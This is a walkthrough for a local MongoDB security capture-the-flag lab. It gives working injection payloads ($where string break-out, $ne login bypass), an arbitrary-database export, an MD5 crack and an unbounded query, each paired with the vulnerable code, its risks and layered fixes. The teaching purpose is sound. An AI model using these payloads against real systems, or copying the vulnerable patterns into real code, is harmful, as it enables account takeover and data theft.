# CTF — Solutions & manual test walkthrough

How to play and verify every challenge **by hand**, the way a player (or your prof) would.
Each challenge has: the exploit, where to type it, the expected result, and a ✅ PASS / ❌ FAIL check.

Flags are **random** — they're regenerated every time `setup.sh`/`--reseed` runs — so this guide shows
the *method* and what a correct result looks like, not the literal `CTF{...}` strings.

---

## 0. Before you start

1. **Open the tunnel** (from your PC, PowerShell):
   ```powershell
   ssh -L 5001:127.0.0.1:5001 lab-vps
   ```
   Leave that window open. It forwards your local `5001` to the game on the VPS.
2. **Open the game:** browse to **http://127.0.0.1:5001/** — you should see
   *"MongoDB Security CTF"* and a list of **5 challenges**, each with a hint, plus a
   **Check a flag** box at the bottom.
3. **What you need:** a browser for challenges 1, 3, 5 (plain GET links). Challenges 2 and 4 send
   a JSON body, so use the **browser console** (F12 → Console) with the `fetch` snippets given below
   — that works the same on any OS. (A command-line alternative is under each one; on Windows, use
   `Invoke-RestMethod`, not `curl.exe` — see the note at challenge 2.)

> **Tip — the flag submit box is the referee.** However you find a flag, paste it into the
> *Check a flag* box on the home page and press **Check**. Green "Correct!" = solved.

---

## Challenge 1 — Hidden products (`$where` injection)

**Bug:** the product search drops your text straight into JavaScript that MongoDB runs, so you can
change the logic. Normal search only shows `public` products; the flag is on an `internal` one.

**Browser steps**
1. Normal search (baseline) — paste in the address bar:
   ```
   http://127.0.0.1:5001/c1/search?q=a
   ```
   → You get a JSON list of public products. **No flag.**
2. Inject — make the condition always true so hidden products come back too:
   ```
   http://127.0.0.1:5001/c1/search?q=')||true||('
   ```
   → The result now includes an `internal_note` reading **`Unreleased - CTF{...}`**.
3. Copy that `CTF{...}` and submit it on the home page.

✅ **PASS:** step 1 shows no flag; step 2 reveals a `CTF{...}`; the submit box says **Correct!**
❌ **FAIL:** step 2 shows the same results as step 1, or an error, or submit says *Not correct*.

### What this challenge is about

MongoDB has an operator called **`$where`** that lets a query run a small piece of **JavaScript**
on the database server for every document it checks. The challenge's search builds that
JavaScript by pasting the user's text into a string:

```python
q  = request.args.get("q", "")
js = f"this.status == 'public' && this.name.includes('{q}')"   # user text goes INSIDE the code
C1.products.find({"$where": js})
```

The developer *meant* the text to be a product name. But because it lands inside code, a
quote character (`'`) ends the string early, and whatever follows is treated as **more code**.
The injected text in step 2 closes the string and adds `|| true`, so the whole condition is
always true. The `status == 'public'` check no longer filters anything, and the hidden
`internal` products come back with their notes.

This is the same family of bug as **SQL injection**. The only difference is the language being
injected (JavaScript here, SQL there). It's in OWASP's Top 10 as **A03: Injection**.

It mirrors **Experiment 1** in `mongo-lab` (`/search/unsafe`).

### Why it's harmful

| Risk | What it means here | In a real app |
|---|---|---|
| **Data exposure** | Unreleased products and their internal notes leak | Drafts, private records or other users' data |
| **Bypassing business rules** | The `public` filter is just text the attacker can cancel | Any "only show X" rule in the query is defeated |
| **Running code on the DB server** | The attacker decides what JavaScript the database executes | Expensive or never-ending code can tie up the database for everyone (denial of service) |
| **Hard to spot** | The request looks like an ordinary search in the logs | Many apps only notice after the data is already out |

The underlying mistake is **mixing data and code**. Once user input becomes part of a program,
the user can rewrite the program.

### How to fix it

Use more than one layer. The first fix closes the hole, and the others limit the damage if a
similar bug slips in elsewhere.

**1. Don't build code from user input. Use a normal structured query instead of `$where`.**
MongoDB treats the values in a structured filter as **data only**, never as code:

```python
import re

q = request.args.get("q", "")
filt = {
    "status": "public",                                        # fixed rule, not built from input
    "name": {"$regex": re.escape(q), "$options": "i"},          # escape() turns symbols into plain text
}
results = C1.products.find(filt, {"_id": 0, "internal_note": 0}).limit(100)
```

- `re.escape(q)` means characters like `'`, `|` or `(` are matched literally, as plain text.
- `status: "public"` is now a real condition the user cannot cancel.

**2. Validate the input.** A product search only needs letters, numbers, spaces and dashes, so
reject anything else and cap the length:

```python
if len(q) > 50 or not re.fullmatch(r"[\w \-]*", q):
    return jsonify(error="Invalid search"), 400
```

**3. Never return fields the page doesn't need.** The projection `{"internal_note": 0}` above
means that even if a hidden product slipped through, its note would not be sent back.

**4. Turn off server-side JavaScript in MongoDB.** If the app never needs `$where`, switch it off
in `mongod.conf`. Then the database refuses any query that tries to run JavaScript:

```yaml
security:
  javascriptEnabled: false   # blocks $where, $function, $accumulator
```

This is the fix used in `mongo-lab` (Experiment 1, git commit `b770269`).

> **Note:** the CTF deliberately keeps JavaScript **on** (see `ctf-game/config/mongod.conf`),
> because challenge 1 needs it to be solvable. Don't copy that setting into a real app.

**5. Least privilege.** Give the app a database login that can only read the collections it
needs. The CTF already does this: challenge 1's login can only reach `ctf_c1`. So even a
successful injection here can't touch the other challenges.

### How to check the fix works

Compare the vulnerable search with the fixed one in `mongo-lab` (`/search/unsafe` vs `/search/safe`):

| Test | Vulnerable `$where` search | Fixed search |
|---|---|---|
| Normal search `q=a` | Public products | Public products (same results) |
| Step 2's injected text | Hidden products + flag | `400 Invalid search`, nothing leaked |
| Any query with JavaScript disabled in MongoDB | — | MongoDB returns an error instead of running it |

✅ **Fixed when:** normal searches still work, the injected text gets rejected or matches
nothing, and no `internal_note` ever appears in a response.

---

## Challenge 2 — Front door (NoSQL login bypass)

**Bug:** the login uses your JSON body directly as the database query. Send a MongoDB operator
instead of a real password and it matches any admin.

This is a `POST` with a JSON body, so the browser address bar can't do it. The most reliable way
(it works the same on Windows, Linux and macOS) is the **browser console**.

**Browser console step** — open http://127.0.0.1:5001/, press **F12**, click **Console**, paste this and press Enter:
```js
fetch("/c2/login",{method:"POST",headers:{"Content-Type":"application/json"},
  body:JSON.stringify({username:{"$ne":null},password:{"$ne":null}})}).then(r=>r.json()).then(console.log)
```
→ It prints an object with `message: "Login successful"`, `role: "admin"`, and an **`admin_note`**
containing `CTF{...}`. Copy that flag into the **Check a flag** box.

<details><summary>Prefer the command line? (curl / PowerShell)</summary>

**Linux / macOS (bash)** — single quotes keep the JSON literal:
```bash
curl -s -X POST http://127.0.0.1:5001/c2/login -H "Content-Type: application/json" \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
```

**Windows PowerShell** — do **not** use `curl.exe` here. Windows PowerShell 5.1 strips the inner
quotes before curl sees them, so the body arrives broken and the login is rejected. Use
`Invoke-RestMethod` with a real object instead (no quoting to get wrong):
```powershell
$body = @{ username = @{ '$ne' = $null }; password = @{ '$ne' = $null } } | ConvertTo-Json
Invoke-RestMethod -Uri http://127.0.0.1:5001/c2/login -Method Post -ContentType 'application/json' -Body $body
```
`'$ne'` is in single quotes so PowerShell keeps it literal instead of treating `$ne` as a variable.
</details>

**Sanity check (should FAIL to log in)** — in the browser console:
```js
fetch("/c2/login",{method:"POST",headers:{"Content-Type":"application/json"},
  body:JSON.stringify({username:"admin",password:"wrong"})}).then(r=>r.json()).then(console.log)
```
→ `{error: "Invalid username or password"}`.

✅ **PASS:** the `$ne` body returns the flag; a wrong real password is rejected; submit says **Correct!**
❌ **FAIL:** the `$ne` body is rejected, or no `admin_note` comes back.

### What this challenge is about

The login takes a JSON body and puts the two values **straight into the database query**:

```python
data  = request.get_json(force=True, silent=True) or {}
query = {"username": data.get("username"), "password": data.get("password")}   # values used as-is
user  = C2.users.find_one(query)
```

The developer expected two **strings**. But JSON can also carry an **object**, and in MongoDB an
object such as `{"$ne": null}` is an **operator**, not a value. It means "not equal to null". So
instead of asking *"is the password `hunter2`?"*, the query asks *"is there any user whose
password is not empty?"* That's true for every account, so the first matching user is returned
(here, an admin) without anyone knowing a password.

This is **NoSQL operator injection**, also under OWASP **A03: Injection**. It mirrors
**Experiment 2** in `mongo-lab` (`/login/unsafe`).

### Why it's harmful

| Risk | What it means here | In a real app |
|---|---|---|
| **Authentication bypass** | Logged in with no password at all | Anyone can enter any account |
| **Privilege escalation** | The match lands on an admin and gets the admin note | Attackers get admin features |
| **Account enumeration** | Other operators such as `$regex` or `$gt` can guess usernames and passwords one character at a time | Credentials leak even when the bypass is blocked |
| **Looks legitimate** | The log shows a successful login | Breaches go unnoticed |

The root cause is **trusting the type** of user input. In MongoDB, the shape of a value (a string
or an object) can change what the query means.

### How to fix it

**1. Check that every input is a plain string before it touches the query.** This alone stops
operator injection:

```python
data = request.get_json(force=True, silent=True)
if not isinstance(data, dict):
    return jsonify(error="Invalid request"), 400
username, password = data.get("username"), data.get("password")
if not isinstance(username, str) or not isinstance(password, str) \
   or not (1 <= len(username) <= 50) or not (1 <= len(password) <= 128):
    return jsonify(error="Invalid username or password"), 400
```

**2. Never put the password in the query.** Look the user up **by username only**, then compare
the password in Python:

```python
user = db.users.find_one({"username": username}, {"password": 1, "role": 1, "username": 1})
if not user or not password_ok(user["password"], password):
    return jsonify(error="Invalid username or password"), 401
```

**3. Store passwords as slow, salted hashes (argon2id)** and check them with `ph.verify()`.
Then a database leak doesn't hand over passwords. That's the Challenge 4 lesson, and
`password_ok()` in `mongo-lab` already handles it.

**4. Use the same error message for every failure** ("Invalid username or password"), so an
attacker can't tell whether the username or the password was wrong.

**5. Optional extras:** rate-limit login attempts, and use a schema validator such as
pydantic or marshmallow, which rejects anything that isn't a string automatically.

These are the fixes in `mongo-lab` (`/login/safe`, Experiment 2, git commit `eadab14`).

### How to check the fix works

Compare `mongo-lab`'s `/login/unsafe` with `/login/safe`:

| Test | Vulnerable login | Fixed login |
|---|---|---|
| Real username + correct password | Logged in | Logged in |
| Real username + wrong password | `401` | `401` |
| `{"$ne": null}` for both fields | **Logged in as admin** | `400 Invalid username or password` |

✅ **Fixed when:** real users can still log in, and any non-string value is rejected before the
database is queried.

---

## Challenge 3 — The whole cabinet (over-privileged login)

**Bug:** the export lets you name *any* database and collection, and the app's login can reach a
secret HR database it should never touch. The flag is in there.

**Browser steps**
1. Default export (baseline):
   ```
   http://127.0.0.1:5001/c3/export
   ```
   → The shop's own products. **No flag.**
2. Reach next door — ask for the secret DB:
   ```
   http://127.0.0.1:5001/c3/export?db=ctf_c3_secret&collection=employees
   ```
   → An employee record with an **`hr_note`** like *"Confidential payroll export token: CTF{...}"*.
3. Submit that flag.

**Isolation check (these should all be refused):** try reading another challenge's data —
```
http://127.0.0.1:5001/c3/export?db=ctf_c1&collection=products
```
→ Expect a JSON **error / not authorized** (403), *not* data. Repeat with `ctf_c2`, `ctf_c4`,
`ctf_c5`, and `ctf_meta` / `challenges` — all must be refused. This proves the exploit can't jump
to other challenges or to the flag hashes.

✅ **PASS:** step 2 gives the flag; every isolation probe is refused; submit says **Correct!**
❌ **FAIL:** step 2 is refused, or any isolation probe returns data.

### What this challenge is about

There are **two mistakes stacked on top of each other**:

1. **An app bug:** the export endpoint lets the caller choose *any* database and collection name:
   ```python
   dbname = request.args.get("db", "ctf_c3")
   coll   = request.args.get("collection", "products")
   docs   = C3C[dbname][coll].find({})          # whatever the caller asked for
   ```
2. **A configuration mistake:** the app's database login has **more permissions than it needs**.
   It can read the HR database `ctf_c3_secret`, which the shop never uses.

Neither mistake alone leaks the HR data. The bug decides *what you can ask for*, and the
login's permissions decide *what the database agrees to give you*. Together they reach
"next door".

The lesson: **turning authentication on is not enough.** What matters is *which* user the app
logs in as, and what that user is allowed to do. This is OWASP **A01: Broken Access Control**
and the **principle of least privilege**. It mirrors **Experiment 3** in `mongo-lab` (see
`EXP3-RUNBOOK.md`).

### Why it's harmful

| Risk | What it means here | In a real app |
|---|---|---|
| **Blast radius** | One shop bug exposes the HR database | One bug in any app exposes *every* database its login can see |
| **Lateral movement** | Moving from shop data to payroll data | From a small app to customer, finance or auth data |
| **Write or delete damage** | (Read-only here) | An over-privileged login can often *drop* or *change* data too |
| **Compliance** | Payroll data reached by a shop endpoint | Personal-data breaches with legal consequences (e.g. GDPR) |

In the `mongo-lab` version, the "over-privileged" user had the **`root`** role. With that, the
same bug could read **every** database on the server, including the user accounts in `admin`.

### How to fix it

Fix **both** layers.

**1. Least privilege (the main fix).** Create a role that can only do what the app needs (here,
`find` on the shop's collections) and log the app in with it:

```javascript
admin.createRole({
  role: "shopApp",
  privileges: [
    { resource: { db: "security_lab", collection: "products" },     actions: ["find"] },
    { resource: { db: "security_lab", collection: "users" },        actions: ["find"] },
    { resource: { db: "security_lab", collection: "transactions" }, actions: ["find"] },
  ],
  roles: [],
});
admin.createUser({ user: "app_least", pwd: process.env.LEAST_PASS,
                   roles: [{ role: "shopApp", db: "admin" }] });
```

The CTF already does this for every *other* challenge, which is why your isolation probes
fail. It leaves `ctf_c3_secret` readable on purpose, so the challenge can be solved.

**2. Don't let the user choose the database or collection.** Fix the database, allow only a
listed set of collections, and return only listed fields:

```python
EXPORTABLE = {"products": {"_id": 0, "name": 1, "category": 1, "price": 1}}

if dbname != "security_lab" or coll not in EXPORTABLE:
    return jsonify(error="Export not allowed"), 400
docs = db[coll].find({"status": "public"}, EXPORTABLE[coll]).limit(20)
```

**3. Separate admin and app logins.** Use an admin user (such as `lab_admin`) only for setup and
seeding. The running app never uses it.

**4. Keep secrets out of the code.** Read the app's password from `.env` or a secrets manager,
never from the source.

These are the fixes in `mongo-lab` (`create-users.js`, `use-app-user.sh least`, `/export/safe`).

### How to check the fix works

| Test | Over-privileged login + unsafe export | Least-privilege login | + Safe export |
|---|---|---|---|
| Export the shop's own products | Works | Works | Works |
| Export the HR database | **Leaks** | `403 not authorized` | `400 Export not allowed` |
| Export the `admin` user list | **Leaks** (root) | `403 not authorized` | `400 Export not allowed` |

✅ **Fixed when:** the app's own data still exports, and every other database is refused,
ideally by **both** the app (400) and the database (403).

---

## Challenge 4 — Stored in the clear (weak password hash)

**Bug:** the profile page hands back the whole account, including a weak **unsalted MD5** password
hash. Crack it, log in, and the login returns the flag (the profile itself never shows the flag).

**Steps**
1. Leak the hash — in the browser:
   ```
   http://127.0.0.1:5001/c4/profile?username=isabella7
   ```
   → Note the `password_md5` value (e.g. `0571749e2ac330a7455809c6b0e7af90`). **No flag here** — that's intended.
2. "Crack" it — this MD5 is the common word **`sunshine`**. (In a real demo you'd show an MD5
   cracker / rainbow-table lookup turning the hash into `sunshine`.)
3. Log in with the cracked password. In the **browser console** (F12 → Console) — works on any OS:
   ```js
   fetch("/c4/login",{method:"POST",headers:{"Content-Type":"application/json"},
     body:JSON.stringify({username:"isabella7",password:"sunshine"})}).then(r=>r.json()).then(console.log)
   ```
   → `message: "Login successful"` **plus a `flag` field** `CTF{...}`.

   <details><summary>Command line instead?</summary>

   **Linux / macOS (bash):**
   ```bash
   curl -s -X POST http://127.0.0.1:5001/c4/login -H "Content-Type: application/json" \
     -d '{"username":"isabella7","password":"sunshine"}'
   ```
   **Windows PowerShell** (`curl.exe` mangles the quotes on 5.1 — use `Invoke-RestMethod`):
   ```powershell
   $body = @{ username = "isabella7"; password = "sunshine" } | ConvertTo-Json
   Invoke-RestMethod -Uri http://127.0.0.1:5001/c4/login -Method Post -ContentType 'application/json' -Body $body
   ```
   </details>
4. Submit the flag.

**Check the profile doesn't shortcut it:** confirm step 1's output has **no** `CTF{...}` — the flag
must come only from a correct login.

✅ **PASS:** profile leaks the MD5 but no flag; login with `sunshine` returns the flag; submit says **Correct!**
❌ **FAIL:** the profile already contains the flag, or the correct-password login doesn't return one.

### What this challenge is about

There are **two mistakes here, too**:

1. **Field exposure:** the profile endpoint returns the **whole** user document, including
   `password_md5`:
   ```python
   user = C4.users.find_one({"username": ...}, {"_id": 0})   # every field except _id
   return jsonify(user)
   ```
2. **Weak password storage:** that hash is **MD5, unsalted**. MD5 was built to be *fast*, and
   without a salt, the same password always produces the same hash. So common passwords like
   `sunshine` can be looked up instantly in precomputed tables (rainbow tables) or online
   lookup sites, or brute-forced at billions of guesses per second on a normal GPU.

Hashing is meant to make a leaked password database useless. Unsalted MD5 doesn't do that. It
just adds a step. This is OWASP **A02: Cryptographic Failures** (plus **A01** for the field
exposure). It mirrors **Experiment 4** in `mongo-lab`.

### Why it's harmful

| Risk | What it means here | In a real app |
|---|---|---|
| **Account takeover** | Profile → hash → password → logged in as `isabella7` | Any user whose profile can be viewed |
| **Password reuse** | — | People reuse passwords, so one leak opens their email, bank and so on |
| **Mass cracking** | One lookup per account | A dumped table of unsalted hashes cracks in minutes, and identical passwords share identical hashes |
| **Other secrets** | — | The same "return everything" bug leaks reset tokens, emails and phone numbers |

### How to fix it

**1. Only return the fields the page needs.** Use an allow-list projection:

```python
PUBLIC_PROFILE = {"_id": 0, "username": 1, "name": 1, "role": 1}
user = db.users.find_one({"username": username}, PUBLIC_PROFILE)
```

Use an **allow-list** ("only these fields") rather than a block-list ("everything except
password"), so new sensitive fields added later stay hidden by default.

**2. Hash passwords with a slow, salted algorithm: argon2id** (or bcrypt/scrypt). Never MD5,
SHA-1 or plain SHA-256:

```python
from argon2 import PasswordHasher
ph = PasswordHasher()

stored = ph.hash("sunshine")        # random salt built in; looks like "$argon2id$v=19$m=65536,..."
ph.verify(stored, "sunshine")       # True; raises VerifyMismatchError if wrong
```

argon2id is deliberately **slow and memory-hungry**, so each guess is expensive, and its
**random salt** gives the same password a different hash every time, so lookup tables don't work.

**3. Migrate existing users.** `mongo-lab/app/exp4_migrate.py` rehashes every plaintext
password to argon2id. It also replaces stored reset tokens with a SHA-256 fingerprint, so a leak
of the database no longer leaks working tokens.

**4. Encourage strong passwords** (length, and checking against breach lists) and rate-limit
logins. These make guessing harder even before a leak.

> **Why does the CTF store its flags with SHA-256 if that's bad for passwords?** Flags are
> **96-bit random strings**, not words people choose, so there's no list of likely values to
> guess from. Slow hashing protects *guessable* secrets; random ones don't need it.

### How to check the fix works

Compare `mongo-lab`'s `/profile/unsafe` with `/profile/safe`, before and after the migration:

| Test | Before the fix | After the fix |
|---|---|---|
| View a profile | Shows the password and reset token | Shows only `username`, `name`, `role` |
| Stored password in the DB | Plaintext or unsalted MD5 | `$argon2id$...`, a different value for every user |
| Log in with the correct password | Works | Still works |

✅ **Fixed when:** no profile response contains a password, hash or token, the stored
passwords start with `$argon2id$`, and real logins still work.

---

## Challenge 5 — No limits (unbounded query)

**Bug:** the orders list puts no ceiling on how much it returns. The flag is buried on **one** order
deep in a 50,000-row collection; a sane page size never reaches it, but asking for *everything* does.

**Browser steps**
1. Normal, bounded listing (baseline):
   ```
   http://127.0.0.1:5001/c5/orders?limit=20
   ```
   → 20 orders, `"note": null`. **No flag.**
2. Ask for everything — `limit=0` means "no limit":
   ```
   http://127.0.0.1:5001/c5/orders?limit=0
   ```
   → `count` is ~50000 and the **`note`** field now reads *"archived order note: CTF{...}"*.
3. Submit the flag.

✅ **PASS:** `limit=20` shows `note: null`; `limit=0` reveals the flag; submit says **Correct!**
❌ **FAIL:** `limit=20` already shows the flag (bound not working), or `limit=0` doesn't.

### What this challenge is about

The orders endpoint lets the caller decide **how much** data to pull, with no upper limit and no
time limit:

```python
limit = int(request.args.get("limit", 20))      # caller-controlled; 0 means "no limit"
docs  = list(C5.orders.find(filt).limit(limit))  # can read the whole collection
```

In MongoDB (and in pymongo), `limit(0)` means **unlimited**. One request can make the
server read, and the app hold in memory, all **50,000** orders. In the CTF, that's how you reach
the one buried order with the flag. In real life, it's how you **slow down or knock over** a
service.

The `mongo-lab` version adds the second half of the problem: there is **no index** on the field
being searched (`customer`). So even a small search makes MongoDB scan *every* document (a
`COLLSCAN`). This is **unindexed, unbounded queries → denial of service**: OWASP API Top 10
**API4: Unrestricted Resource Consumption**. It mirrors **Experiment 5**.

### Why it's harmful

| Risk | What it means here | In a real app |
|---|---|---|
| **Denial of service** | One request reads 50k documents | A few repeated requests make the database and app slow or crash for **everyone** |
| **Memory blow-up** | The app loads the whole result into a list | The app process runs out of memory and restarts |
| **Bulk data scraping** | Every order is downloaded at once | Competitors or attackers download the whole dataset in one go |
| **Cost** | Shared VPS CPU is used up | On cloud databases, full scans cost real money |

This is also why the CTF has **CPU and memory caps** in `docker-compose.yml`: on a shared VPS,
one heavy query shouldn't be able to starve the other students' projects.

### How to fix it

**1. Validate and cap `limit`.** Accept only a whole number in a sensible range, and never `0`:

```python
limit = request.args.get("limit", "20")
if not limit.isdigit() or not 1 <= int(limit) <= 50:
    return jsonify(error="limit must be 1-50"), 400
```

**2. Require a selective filter.** Don't allow "list everything". Require a valid customer id:

```python
if not re.fullmatch(r"cust\d{5}", customer):
    return jsonify(error="customer must look like cust00042"), 400
```

**3. Add an index that matches the query.** Then MongoDB jumps straight to the right documents
instead of scanning them all:

```javascript
db.orders.createIndex({ customer: 1, created_at: -1 })
```

You can check it with `.explain("executionStats")`: before the index it shows `COLLSCAN` and
every document examined (about 300,000 in the `mongo-lab` collection); after, it shows `IXSCAN` and only the 20 documents actually returned.

**4. Set a time limit on every query** so even a bad one gets cut off:

```python
db.orders.find({"customer": customer}).sort("created_at", -1).limit(int(limit)).max_time_ms(500)
# raises ExecutionTimeout after 500 ms -> return 503 instead of hanging
```

**5. Use pagination for big lists** (the next page starts after the last `created_at` seen),
and add **rate limiting** in front of the API.

These are the fixes in `mongo-lab` (`/orders/safe`, `seed-exp5.js`, `exp5-demo.sh`).

> **The earlier `limit=abc` fix is related, but different.** It stopped bad input from crashing the
> app (500 → 400), but it deliberately left `limit=0` working so the challenge can still be solved.

### How to check the fix works

Compare `mongo-lab`'s `/orders/unsafe` with `/orders/safe`:

| Test | Vulnerable orders | Fixed orders |
|---|---|---|
| `customer=cust00042&limit=20` | Works, but scans every document without the index | Works quickly using the index |
| `limit=0` (everything) | **Returns all 50,000** | `400` (limit must be 1–50) |
| No customer at all | Returns orders from everyone | `400` (customer required) |
| A query that runs too long | Hangs | Cut off at 500 ms → `503` |

✅ **Fixed when:** normal lookups still work and are fast (`IXSCAN`), and no request can pull more
than 50 rows or run longer than 500 ms.

---

## The flag checker itself (quick sanity)

On the home page's **Check a flag** box:

| Try this | Expected |
|---|---|
| A real flag you found | Green **"Correct! You solved challenge N…"** |
| `CTF{000000000000000000000000}` (made up) | Red **"Not correct. Keep trying."** |
| Empty box, press Check | **"Enter a flag like CTF{...}."** |
| A real flag with spaces around it | Still **Correct!** (spaces are trimmed) |

The checker only compares a SHA-256 hash, so it never stores or leaks the real flags.

---

## One-page checklist

| # | Challenge | Do this | Looks right when… |
|---|---|---|---|
| 1 | Hidden products | `c1/search?q=')||true||('` | an `internal_note` with a flag appears |
| 2 | Front door | `c2/login` with `$ne` operators | `admin_note` + flag returned |
| 3 | The whole cabinet | `c3/export?db=ctf_c3_secret&collection=employees` | `hr_note` with a flag; other DBs refused |
| 4 | Stored in the clear | profile `isabella7` → crack MD5 (`sunshine`) → `c4/login` | login returns a `flag`; profile does not |
| 5 | No limits | `c5/orders?limit=0` | `note` carries a flag; `limit=20` does not |
| — | Checker | submit each flag | 5× **Correct!**, wrong flag rejected |

**All 5 green + isolation probes refused + wrong flag rejected = the game works as intended.**

---

### Notes
- Prefer the automated version? `bash scripts/ctf-test.sh` on the VPS runs all of this as 17 checks.
- If a flag won't submit, you probably copied an extra character — grab exactly `CTF{...}` including
  the braces.
- Challenges 2 and 4 can't be done from the browser **address bar** because they need a POST with a
  JSON body. The simplest way is the **browser console** (`fetch`, shown in each challenge); a
  terminal (`curl` on Linux/macOS, `Invoke-RestMethod` on Windows) or an API client like Postman
  works too.
- **Windows gotcha:** don't use `curl.exe` in Windows PowerShell for these — version 5.1 strips the
  quotes out of the JSON before curl runs, so the login fails even though the command looks right.
  Use the browser console or `Invoke-RestMethod`.

---

## Browser version — play every challenge from its page

Open `/c1` to `/c5` (linked from the home page). No `curl` or developer console is needed.
Each page has a flag box that checks that challenge's flag. The older steps above still work.

| Page | What to do on the page |
|---|---|
| `/c1` | Search for `') \|\| true \|\| ('` and read the `internal_note` of the hidden product. |
| `/c2` | Replace the body with `{"username":{"$ne":null},"password":{"$ne":null}}` and log in. |
| `/c3` | List databases, pick `ctf_c3_secret`, list its collections, pick `employees`, then Export. |
| `/c4` | Open customer `isabella7`, crack the MD5 with your own tool (`sunshine`), then log in. |
| `/c5` | Set Limit to `0` and read the `note`. |
